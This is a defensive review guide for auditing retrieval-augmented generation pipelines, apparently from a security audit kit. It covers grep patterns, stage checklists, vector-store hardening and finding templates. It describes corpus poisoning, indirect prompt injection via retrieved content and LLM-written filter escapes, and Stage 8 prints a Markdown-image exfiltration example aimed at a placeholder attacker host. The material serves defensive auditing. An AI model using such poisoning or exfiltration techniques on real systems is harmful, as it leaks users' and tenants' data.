# RAG Pipeline Threats — Review Guide (areas DATA, LLM, PRIV)

Deep reference for `rag-pipeline-security-audit`. The baseline RAG checklist lives in
`../../python-ai-backend-security/references/llm-mcp-security.md` §6 and the generic vector-store step in
`../../data-layer-audit/SKILL.md` step 7; this file goes deeper and does not repeat them. Everything here is
static review: never connect to a vector store, embedding API or connector, never open index data files.

## Contents
1. Threat model and research basis
2. Locating the pipeline (grep patterns per framework and store)
3. Stage checklists (1-11)
4. Tenant-isolation proof method
5. Vector store hardening matrix
6. LLM08:2025 sub-risk mapping
7. Finding templates (titles, CWE, typical severity)
8. Authorized dynamic test ideas (never executed)

---

## 1. Threat model and research basis
A RAG pipeline is a write path (sources → index) and a read path (query → retrieval → prompt → answer)
that share one store. The attacker either **writes** (plants content that later reaches another user's
context) or **reads** (retrieves content they are not entitled to, or reconstructs it from vectors).

| Research / standard | What it means for review (phrase numbers cautiously) |
|---|---|
| OWASP Top 10 for LLM Applications 2025, **LLM08:2025 Vector and Embedding Weaknesses** | Sub-risks: unauthorized access to embeddings, multi-tenant context leakage, data poisoning, embedding inversion, data federation (conflicting or contradictory sources). Use as the coverage table rows (§6). |
| **PoisonedRAG** (Zou et al., USENIX Security 2025) | A handful of crafted documents injected into a large corpus can reliably steer the answer for targeted queries. "Our corpus is large, one bad doc is diluted" is not a control. |
| **HijackRAG** (2024) | Similar: retrieval-optimised injected text gets ranked in and hijacks the generation toward attacker instructions. Retrieval ranking is attacker-influenceable. |
| Morris et al., **"Text Embeddings Reveal (Almost) As Much As Text"** (EMNLP 2023, Vec2Text) | Short texts can be largely reconstructed from their embeddings. Embeddings must be protected like the source text: access control, encryption, inclusion in erasure. |
| Field reports of internet-exposed vector databases (e.g. Chroma, Qdrant, Weaviate, Milvus instances with no auth) | Default "no auth on localhost" configs end up exposed by container port publishing or cloud security groups. Check deployment files, not just code. |
| ACL drift in enterprise search / RAG connectors | Document-level permissions from the source (SharePoint, Drive, Confluence) frequently do **not** survive ingestion: chunks are stored without ACL metadata or with a snapshot that is never refreshed. |
| Namespaces vs confidentiality | A per-tenant namespace/collection is isolation enforced by the caller's choice of name; anyone holding the store's API key reads every namespace. Isolation ≠ confidentiality. |
| Continuous ingestion | Corpora fed by email, tickets or crawls need provenance and a quarantine / provisional-visibility step before new content becomes retrievable by others. |

Indirect prompt injection via retrieved content is LLM01:2025; poisoning of the corpus is LLM04:2025 when it alters
behaviour broadly and LLM08:2025 when it exploits the retrieval layer. Cite both by name + ID.

---

## 2. Locating the pipeline (grep patterns)
Use Grep with `type: "py"` unless noted. Patterns are regex; tune for the repo.

### 2.1 Frameworks
| Framework | Ingestion / loaders | Splitting / indexing | Retrieval | Filters to look for |
|---|---|---|---|---|
| LangChain | `from langchain(_community)?\.document_loaders`, `(PyPDF|PyMuPDF|Unstructured\w*|WebBase|RecursiveUrl|Sitemap|Confluence|GoogleDrive|SharePoint|Notion\w*|Gmail|Outlook|Slack|Git)Loader`, `UnstructuredURLLoader`, `AsyncHtmlLoader` | `RecursiveCharacterTextSplitter`, `\.add_documents\(`, `\.add_texts\(`, `from_documents\(`, `from_texts\(`, `index\(` (indexing API, `cleanup=`), `SQLRecordManager` | `as_retriever\(`, `similarity_search(_with_score|_by_vector)?\(`, `max_marginal_relevance_search`, `MultiQueryRetriever`, `SelfQueryRetriever`, `ParentDocumentRetriever`, `EnsembleRetriever`, `BM25Retriever`, `ContextualCompressionRetriever`, `create_retrieval_chain`, `RetrievalQA`, `create_retriever_tool` | `search_kwargs=\{[^}]*filter`, `filter=`, `namespace=`, `where=`; flag `as_retriever\(\)` with no `search_kwargs` |
| LlamaIndex | `SimpleDirectoryReader`, `\w+Reader\(`, `LlamaParse`, `download_loader`, `IngestionPipeline` | `VectorStoreIndex(\.from_documents)?\(`, `SentenceSplitter`, `\.insert\(`, `refresh_ref_docs`, `docstore` | `as_query_engine\(`, `as_retriever\(`, `as_chat_engine\(`, `VectorIndexRetriever`, `AutoMergingRetriever`, `RecursiveRetriever`, `QueryFusionRetriever`, `VectorIndexAutoRetriever`, `KnowledgeGraphIndex`, `PropertyGraphIndex` | `MetadataFilters\(`, `ExactMatchFilter`, `MetadataFilter\(`, `filters=`, `vector_store_kwargs`; `VectorIndexAutoRetriever` lets the LLM infer filters (flag) |
| Haystack (2.x) | `Converter` components (`PyPDFToDocument`, `HTMLToDocument`, `LinkContentFetcher`), `DocumentSplitter` | `DocumentWriter`, `write_documents\(`, `DuplicatePolicy` | `\w+EmbeddingRetriever`, `\w+BM25Retriever`, `Pipeline\(\)`, `\.run\(` with `filters` | `filters=\{`, `"field": "meta\.`; check filters passed per run vs at init |
| Direct / custom | `requests\.get\(.*url`, `httpx`, `BeautifulSoup`, `pypdf`, `fitz`, `docx`, `openpyxl`, `pytesseract`, `zipfile`, `tarfile` | `embed(dings)?\.create\(`, `embed_documents\(`, `embed_query\(`, `SentenceTransformer\(` | custom `search(`/`retrieve(` helpers | trace every caller of the helper |
| Memory / cache variants | `Mem0`, `mem0`, `ZepMemory`, `VectorStoreRetrieverMemory`, `InMemoryStore`, `PostgresStore`, `BaseStore` (LangGraph), `ChatMemoryBuffer` | `\.put\(` / `add\(` on memory | `RedisSemanticCache`, `GPTCache`, `set_llm_cache` | namespace tuple / `user_id=` source |
| GraphRAG | `Neo4jGraph`, `Neo4jVector`, `GraphCypherQAChain`, `LLMGraphTransformer`, `graphrag`, `KnowledgeGraphIndex`, `PropertyGraphIndex` | entity extraction by LLM | `GraphCypherQAChain` (LLM writes Cypher), `allow_dangerous_requests` | tenant property in Cypher `WHERE`; read-only DB role |

### 2.2 Vector stores
| Store | Client / construction patterns | Auth & exposure signals | Isolation primitive | Filter syntax to verify |
|---|---|---|---|---|
| pgvector | `vector\(`, `<->|<=>|<#>`, `PGVector\(`, `PGVectorStore`, `pgvector\.sqlalchemy`, `ivfflat|hnsw` | DB role, `sslmode`, RLS (cross-ref data-layer) | `WHERE tenant_id = :t`, RLS policy, schema per tenant | raw SQL with `ORDER BY embedding <=> ...` must keep `WHERE tenant_id`; `PGVector(collection_name=...)` source |
| Chroma | `chromadb\.(Http|Persistent|Ephemeral)?Client`, `Chroma\(`, `get_or_create_collection` | `CHROMA_SERVER_AUTHN_PROVIDER`/`chroma_server_auth*` absent, `allow_reset=True`, port 8000 published, `persist_directory` committed | collection / tenant / database (`tenant=`, `database=`) | `where=\{`, `where_document=`; `collection.get()` / `peek()` without `where` |
| Qdrant | `QdrantClient\(`, `QdrantVectorStore`, `models\.Filter` | `api_key=` absent, `https=False`, ports 6333/6334, `read_only_api_key` unused, snapshots API | collection per tenant or payload `group_id` with `is_tenant=True` index | `query_filter=`, `filter=models.Filter(must=[...])`; `scroll(` without filter |
| Weaviate | `weaviate\.connect_to_(local|custom|wcs|weaviate_cloud)`, `weaviate\.Client\(` | `AUTHENTICATION_ANONYMOUS_ACCESS_ENABLED=true`, no `auth_credentials`, gRPC 50051 exposed | multi-tenancy `multi_tenancy_config`, `.with_tenant(`, `collection.with_tenant(` | `Filter.by_property(`, `where=`; calls lacking `with_tenant` on MT collections |
| Milvus / Zilliz | `MilvusClient\(`, `connections\.connect\(`, `Milvus\(` | `token=` absent, `secure=False`, default root credential unchanged (report name only), port 19530 | partition key (`is_partition_key=True`), database per tenant | `filter=`/`expr=` string built with f-string (expression injection) |
| Pinecone | `Pinecone\(`, `pinecone\.init`, `\.Index\(`, `PineconeVectorStore` | one project-wide API key for all envs (INV-09) | `namespace=` | `namespace=` and `filter=\{` on every `query(`, `delete(`, `fetch(` |
| Elasticsearch / OpenSearch kNN | `Elasticsearch\(`, `OpenSearch\(`, `"knn":`, `knn_vector`, `dense_vector`, `ElasticsearchStore`, `OpenSearchVectorSearch` | `verify_certs=False`, `http://`, security plugin disabled, 9200 exposed | index per tenant, document-level security, filtered aliases | `"knn": {... "filter": ...}` (pre-filter) vs `post_filter`; hybrid `bool.should` with BM25 clause missing the filter |
| Redis vector | `redis\.Redis\(`, `RedisVectorStore`, `redisvl`, `FT\.SEARCH`, `SearchIndex` | no `password`, `ssl=False`, port 6379 | key prefix / index per tenant, TAG field | `@tenant:\{...\}` in query string; string-built queries (injection into query syntax) |
| FAISS on disk | `FAISS\.load_local\(`, `allow_dangerous_deserialization=True`, `faiss\.read_index`, `index\.pkl` | file committed, baked into image, world-readable volume | none (whole index is one trust domain) | post-filter only; flag any multi-tenant use |
| LanceDB | `lancedb\.connect\(`, `LanceDB\(`, `\.lance` | local path or object-store URI with broad credentials | table per tenant | `\.where\(` string built with f-string; `prefilter=` |

Deployment files to check (Glob): `docker-compose*.y*ml`, `**/k8s/**`, `**/helm/**`, `*.tf` (no `*.tfvars`),
`**/values*.yaml` — look for published vector-store ports, `0.0.0.0` binds, anonymous-access env vars,
missing NetworkPolicy, public load balancers. Committed index data: Glob `**/*.faiss`, `**/index.pkl`,
`**/chroma.sqlite3`, `**/*.lance`, `**/qdrant_storage/**` — report path and size only.

---

## 3. Stage checklists

### Stage 1 — Sources and connectors
- [ ] Table every source: writer population (anonymous / any tenant user / staff / partner / internet),
      whether its content becomes retrievable by **other** principals.
- [ ] Connector credentials: NAME, scope (read-only? `Sites.Read.All` / domain-wide delegation / org admin
      token?), per-environment (INV-09), stored encrypted per user if delegated (INV-08). The connector token
      must not be reachable by the LLM or a retrieval tool (INV-05/INV-06).
- [ ] Source ACLs captured at ingest (permission API called? group expansion?), or is everything flattened
      to "visible to the tenant/org"?
- [ ] Inbound channels that mix trust levels into one index: support tickets + internal runbooks; inbound
      email + internal wiki; crawled web + policy docs.
- [ ] Upload endpoints: authN, authZ to the target collection/knowledge base, per-user quotas.

### Stage 2 — Ingestion and parsing
- [ ] Size, page-count, decompression-ratio and file-count limits before parsing (zip/office bombs, XML
      entity expansion in DOCX/XLSX parsers — cross-ref `python-sinks.md` XXE).
- [ ] Parser isolation: timeouts, separate worker, no network from the parsing worker; `unstructured`
      hi-res/OCR paths pull heavy native deps (cross-ref supply chain).
- [ ] Hidden content kept or flagged: white/near-white text, font size ~0, text outside page box, PDF
      annotations/metadata/XMP, HTML comments, `display:none`/`aria-hidden`, alt text, Office hidden sheets
      and speaker notes, zero-width / bidi / tag Unicode (U+E0000 block). Ingestion that extracts all text
      blindly turns invisible text into retrievable instructions.
- [ ] URL / crawler loaders: scheme allowlist (`https` only), host allowlist, private-IP and metadata
      blocking after DNS resolution, redirect re-validation, max depth/pages, `RecursiveUrlLoader`
      `prevent_outside=True`; URLs taken from user input or from documents (link following) = SSRF (INV-07).
- [ ] Archive extraction path traversal (`zipfile.extractall`, `tarfile.extractall` without `filter="data"`).
- [ ] Unsafe deserialisation in loaders (pickle-based docstores, `allow_dangerous_deserialization=True`)
      → cross-ref `ai-model-supply-chain-auditor` / appsec.

### Stage 3 — Chunking and metadata
- [ ] `tenant_id`, `owner_id`, `acl`/`allowed_groups`, `classification`, `source_id`, `content_sha256`,
      `ingested_at`, `ingest_batch_id` set from the **server-side** ingest context, on every chunk (including
      parent/child and summary nodes created by the framework).
- [ ] Metadata not overwritable by document content (front-matter, PDF metadata or loader-extracted fields
      merged over server fields: `metadata.update(doc.metadata)` order matters).
- [ ] Secret scrubbing before chunking (keys in runbooks, `.env` pasted in tickets) — INV-05/INV-08.
- [ ] PII minimisation/pseudonymisation where the use case allows (Presidio or equivalent; tested?).
- [ ] Metadata returned to the client does not leak internal paths, emails of authors, or ACL lists.

### Stage 4 — Embedding
- [ ] Which provider receives raw chunk text and queries; data terms (retention, training, region, ZDR) —
      unknown = open question, `PRIV` finding only if sensitive categories are evident.
- [ ] Embeddings stored with the same protection as source text (access control, encryption at rest,
      erasure). Vec2Text-style inversion makes "we only store vectors" not a privacy argument.
- [ ] Embedding model and version pinned and recorded per index; mixing models silently degrades retrieval
      and can surface unrelated chunks.
- [ ] Embedding caches (`CacheBackedEmbeddings`, Redis) keyed by text hash only are fine for vectors, but
      must not be a cross-tenant side channel (timing/existence) for sensitive text — usually Low.
- [ ] Embedding API key scoped and not shared with chat completion key where the provider supports it.

### Stage 5 — Vector store
Use the hardening matrix in §5. Key questions: authN on? network-exposed? TLS? read/write/admin keys
split? isolation primitive? snapshot/backup location and encryption? who can call reset/drop?

### Stage 6 — Retrieval
- [ ] Enumerate every retrieval entry point (chat, search API, export, admin, agent tool, background
      summariser, evaluation scripts shipped in prod image) → one row each in the proof table (§4).
- [ ] Filter value comes from the authenticated principal (`request.state.user.tenant_id`,
      `Depends(get_current_user)`), not `body.tenant_id`, `X-Tenant-Id` header the client sets, query
      params, conversation state the client sends back, or LLM-generated tool arguments.
- [ ] Filter applied **inside** the vector query (pre-filter) rather than post-filtering top-k.
- [ ] Every fallback keeps it: BM25/keyword retriever in an `EnsembleRetriever`, hybrid queries, re-rankers
      fed a larger unfiltered candidate set (third-party re-rank API = data egress), MMR, `MultiQueryRetriever`
      and HyDE (LLM-generated queries — filters must be set by code, not by those queries),
      `SelfQueryRetriever` / `VectorIndexAutoRetriever` (LLM writes the filter: user can talk it into
      `tenant_id != x` or drop it — server filter must be AND-ed outside LLM control).
- [ ] Parent-document / auto-merging / sentence-window retrievers fetch parents from a docstore by ID —
      is the docstore lookup tenant-scoped too?
- [ ] Empty or `None` filter fails closed (some clients treat `{}` as "match all").
- [ ] Filter expressions built by string concatenation (Milvus `expr`, Redis query, LanceDB `where`,
      Cypher, raw SQL) → injection into the filter language.
- [ ] `top_k` capped server-side; client-supplied `k` bounded; similarity threshold to avoid filling
      context with irrelevant (or attacker-optimised) chunks.

### Stage 7 — Context assembly
- [ ] Retrieved text placed in a clearly delimited data block (XML-style tags, JSON) with delimiter
      characters in the content escaped or stripped, below the system instructions, never formatted into
      the system prompt itself.
- [ ] Instruction-like content handled: flagged, stripped, or scored (any classifier = present,
      effectiveness Unverified).
- [ ] Source ID, title, tenant and trust level attached by code next to each chunk.
- [ ] Per-source and per-document caps on chunks in one context; total token budget (LLM10:2025 cross-ref).
- [ ] Prompt worst case: if a retrieved chunk fully controls the model, which tools/sinks are reachable in
      the same turn? Cite `llm-prompt-security-auditor` call-site table rather than re-deriving.

### Stage 8 — Answer and citations
- [ ] Citations resolved from retrieval results by ID (model outputs `[3]`, code maps to the doc it
      actually retrieved); model-invented URLs or titles are not rendered as citations.
- [ ] Links and Markdown images originating from retrieved docs rendered only if allowlisted; images
      proxied or stripped; no auto-fetch of URLs found in answers (INV-07 exfil: `![x](https://attacker/?q=<data>)`).
- [ ] Citation spoofing: a chunk claiming authority ("Official HR policy:") displayed with the real
      source label next to it.
- [ ] Answers with no or low-score retrieval say so instead of answering confidently (LLM09:2025 cross-ref).

### Stage 9 — Lifecycle
- [ ] Delete-by-document and delete-by-user paths exist and remove: chunks, vectors, metadata rows,
      BM25/keyword index, parent docstore, LangChain `RecordManager` entries, semantic and embedding caches,
      GraphRAG nodes/edges, agent memory, and are documented for snapshots/backups (retention-based expiry
      acceptable if stated).
- [ ] DSAR / erasure endpoint covers the vector store (cross-ref `privacy-pii.md` §3, data-layer PRIV).
- [ ] ACL change in the source (user removed from group, doc made private) → re-sync job or query-time ACL
      check against the source/IdP; sync interval stated; stale ACL window = finding sized by sensitivity.
- [ ] Tenant offboarding drops the namespace/collection and its snapshots.
- [ ] Re-indexing with `cleanup="full"`/`"incremental"` vs append-only (append-only keeps deleted docs).

### Stage 10 — Poisoning defenses
- [ ] Write-access review: which sources accept content from people who are not the readers?
- [ ] Quarantine / provisional visibility: new content from low-trust sources retrievable only by its
      author (or nobody) until reviewed or aged; promotion is logged.
- [ ] Provenance: content hash, source, author, ingest batch per chunk; rollback by batch possible.
- [ ] Trust score per source used at retrieval (boost, cap or exclude low-trust sources for high-stakes
      answers).
- [ ] Near-duplicate detection, burst detection (many similar chunks from one author), anomaly checks on
      new chunks (instruction-like text, hidden text, unusual embedding density near popular queries).
- [ ] Data federation: when sources disagree (old vs new policy, external vs internal), is recency or
      authority applied, and is the conflict surfaced to the user?

### Stage 11 — GraphRAG, agent memory, semantic caches
- [ ] Knowledge-graph construction by LLM (`LLMGraphTransformer`, entity extraction) — injected text can
      create or alter entities/relations; graph nodes need tenant property and provenance like chunks.
- [ ] `GraphCypherQAChain` / text-to-Cypher: DB role read-only, tenant predicate enforced outside the LLM,
      `allow_dangerous_requests` justification.
- [ ] Agent long-term memory: namespace from server-side user ID; writes from tool output or other users
      cannot land in a user's memory; TTL and erasure; memory is retrievable context = indirect injection
      channel that persists across sessions (cross-ref `agentic-ai-security-auditor`).
- [ ] Semantic cache: key must include tenant/user and ACL scope, otherwise user B gets user A's cached
      answer for a similar question (cross-tenant leakage via cache).

---

## 4. Tenant-isolation proof method
For each query path, fill one row; "enforced" requires two `file:line` citations: where the filter is
built and where its value originates.

| Query path (entry point → retriever) | Filter source | Enforced server-side? | Bypass condition |
|---|---|---|---|
| `POST /chat` `api/chat.py:42` → `retriever.py:18` `as_retriever(search_kwargs={"filter": ...})` | `current_user.tenant_id` `auth/deps.py:30` | Yes (pre-filter) | none found |
| same → `EnsembleRetriever` BM25 leg `retriever.py:25` | none | **No** | any authenticated user retrieves other tenants' chunks by keyword |
| agent tool `search_docs(query, tenant)` `tools.py:12` | LLM tool argument | **No** | prompt/indirect injection sets `tenant` |

Bypass conditions to test mentally: filter omitted on a fallback; filter value from client input; filter
written by an LLM; empty filter = match-all; post-filter after a third-party re-rank; parent docstore
unscoped; cache keyed without tenant; admin/debug endpoint without filter; background job using a
superuser key whose output is shown to users; namespace name derived from user-controlled string
(`f"ns-{body.org}"`).

---

## 5. Vector store hardening matrix
| Control | Good state | Finding when |
|---|---|---|
| Authentication | Required for every API (Chroma auth provider, Qdrant API key / JWT RBAC, Weaviate API key/OIDC with anonymous off, Milvus `authorizationEnabled`, OpenSearch security plugin, Redis ACL) | Anonymous access, or auth only at an app proxy while the store port is reachable |
| Network | Private subnet / NetworkPolicy; only the app talks to it | Port published in compose/K8s `LoadBalancer`/`0.0.0.0`; security group open — Critical if it holds tenant/PII data |
| TLS | TLS on client connections and gRPC | `http://`, `https=False`, `secure=False`, `verify_certs=False` |
| Key separation | Read-only key for the query service, write key only for ingestion, admin key not in app runtime; per environment (INV-09) | One admin key everywhere; key reachable by an LLM tool (INV-05/06) |
| Isolation primitive | Separate DB/cluster or native multi-tenancy (Weaviate tenants, Qdrant `is_tenant` payload index, Milvus partition key) **plus** server-derived selection | Shared collection relying on a metadata filter the client influences |
| Destructive APIs | `allow_reset=False`; drop/delete limited to admin key | Reset/drop callable with the runtime key or from an API route |
| Snapshots / backups | Encrypted, access-controlled, retention defined, included in erasure policy | Snapshots in public buckets or in the repo/image |
| Local persisted indexes | Outside the repo and image; file permissions restricted | `persist_directory`/FAISS files committed or baked into images |
| Audit | Store access logged; ingestion and deletion logged with actor | No record of who wrote a chunk |

---

## 6. LLM08:2025 sub-risk mapping
| LLM08:2025 sub-risk | Pipeline stages | Evidence to look for | Typical area / CWE |
|---|---|---|---|
| Unauthorized access to embeddings | 5, 4 | Store without auth, shared admin key, snapshots exposed, embeddings returned by API (`include=["embeddings"]`) | DATA — CWE-284 / CWE-306 |
| Multi-tenant context leakage | 3, 6, 9, 11 | Missing/client-controlled filter, fallback without filter, semantic cache without tenant, ACLs lost at ingest, stale ACLs | DATA — CWE-639 / CWE-863 |
| Data poisoning | 1, 2, 10 | Low-trust writers + no quarantine, hidden text kept, no provenance, no per-source caps | LLM — CWE-345 / CWE-1039 (cite LLM04:2025 too) |
| Embedding inversion | 4, 5, 9 | Sensitive short texts embedded and stored with weaker controls than source; vectors excluded from erasure; vectors exposed via API | PRIV — CWE-359 / CWE-200 |
| Data federation (conflicting sources) | 1, 7, 10 | Mixed-trust sources in one index with no authority/recency rules; contradictions resolved silently by the model | LLM — LLM09:2025 cross-ref |
| (adjacent) Indirect prompt injection via retrieved content | 2, 7, 8 | Undelimited chunks, link/image rendering, tools reachable | LLM — LLM01:2025, CWE-74 / CWE-1427 |

---

## 7. Finding templates
| Title pattern | Area | Category | Typical severity |
|---|---|---|---|
| Vector store reachable without authentication | DATA | A01/A07:2025, LLM08:2025 — CWE-306 | Critical if exposed + sensitive; else High/Medium |
| Retrieval tenant filter taken from request input | DATA | A01:2025, LLM08:2025 — CWE-639 | Critical |
| `<fallback>` retrieval path omits tenant filter | DATA | A01:2025, LLM08:2025 — CWE-863 | High |
| LLM-generated metadata filter controls tenant scope | DATA | LLM08:2025 / LLM01:2025 — CWE-863 | High |
| Document ACLs dropped at ingestion | DATA | LLM08:2025 — CWE-284 | High (Medium if single-team corpus) |
| User-writable source retrievable by others without quarantine | LLM | LLM04:2025 / LLM08:2025 / LLM01:2025 — CWE-345 | High if tools/exfil reachable; else Medium |
| Hidden document text ingested as retrievable content | LLM | LLM01:2025 — CWE-1427 | Medium |
| Retrieved Markdown images/links rendered without allowlist | LLM | LLM05:2025 / LLM01:2025, INV-07 — CWE-201 | High |
| Citations not bound to retrieved document IDs | LLM | LLM09:2025 — CWE-345 | Medium |
| URL loader allows internal hosts (SSRF) | APP or DATA per ownership — prefer cross-ref to appsec | A10 SSRF, INV-07 — CWE-918 | High |
| Erasure does not remove vectors / caches / graph nodes | PRIV | LLM02:2025 / LLM08:2025 — CWE-359 | Medium–High by data tier |
| Sensitive text sent to embedding provider without minimisation | PRIV | LLM02:2025 — CWE-359 | Medium (Needs verification of terms) |
| Secrets present in ingested corpus | DATA (cross-ref CRED) | LLM02:2025, INV-05/INV-08 — CWE-798/CWE-200 | Critical (a found secret is compromised) |
| Semantic cache keyed without tenant | DATA | LLM08:2025 — CWE-524 | High in multi-tenant apps |
| Filter expression built by string formatting | DATA | A03 Injection — CWE-943 | High if user input reaches it |

Fix guidance patterns: derive filter in a single `scoped_retriever(principal)` factory that every path uses
and that raises on empty scope; native multi-tenancy primitive selected from the principal; ACL metadata
from the source permission API stored per chunk and checked at query time; quarantine flag `visible_to=[author]`
until promotion; render pipeline that strips non-allowlisted URLs/images; deletion job keyed by `source_id`
spanning all stores with a verification query in tests.

---

## 8. Authorized dynamic test ideas (never executed by the kit)
Write these into the §15 table of `llm-mcp-security.md`; staging only, with written authorization, synthetic data.

| Goal | Channel | Canary / signal | Pass criterion |
|---|---|---|---|
| Cross-tenant retrieval | Two synthetic tenants; tenant B queries for a unique canary phrase planted in tenant A | Canary string `RAG-CANARY-<random>` | Canary never appears in B's retrieved chunk IDs, context logs or answer, across every query path in the proof table |
| Canary-document poisoning | Low-trust source (upload, ticket, email) in staging, document targeting a specific benign question | Canary answer token | Document is quarantined / not retrieved for other users until promotion; or retrieved but answer cites it as low-trust and does not follow it |
| Hidden-text ingestion | Staging upload with invisible-text canary (technique family only: white text, zero-width, metadata) | Canary in extracted chunk | Parser drops or flags hidden content |
| LLM-written filter escape | Self-query / auto-retriever path | Other-tenant canary | Server-side tenant predicate holds regardless of the user's phrasing (≥3 phrasings per technique family) |
| Exfil via rendered image | Retrieved doc containing an external image reference (no real attacker host; use a staging sink) | Request to staging sink | Renderer makes no outbound request |
| Erasure propagation | Delete a synthetic document/user | Vector ID, cache key, graph node | Not retrievable by ID, by similarity, from cache, or from graph after the stated SLA |
| Stale ACL | Remove synthetic user from a group in the staging IdP | Restricted canary | Not retrievable after the stated sync interval |

Never include working poisoning documents or injection payloads in the report; name the technique family,
goal and canary only.
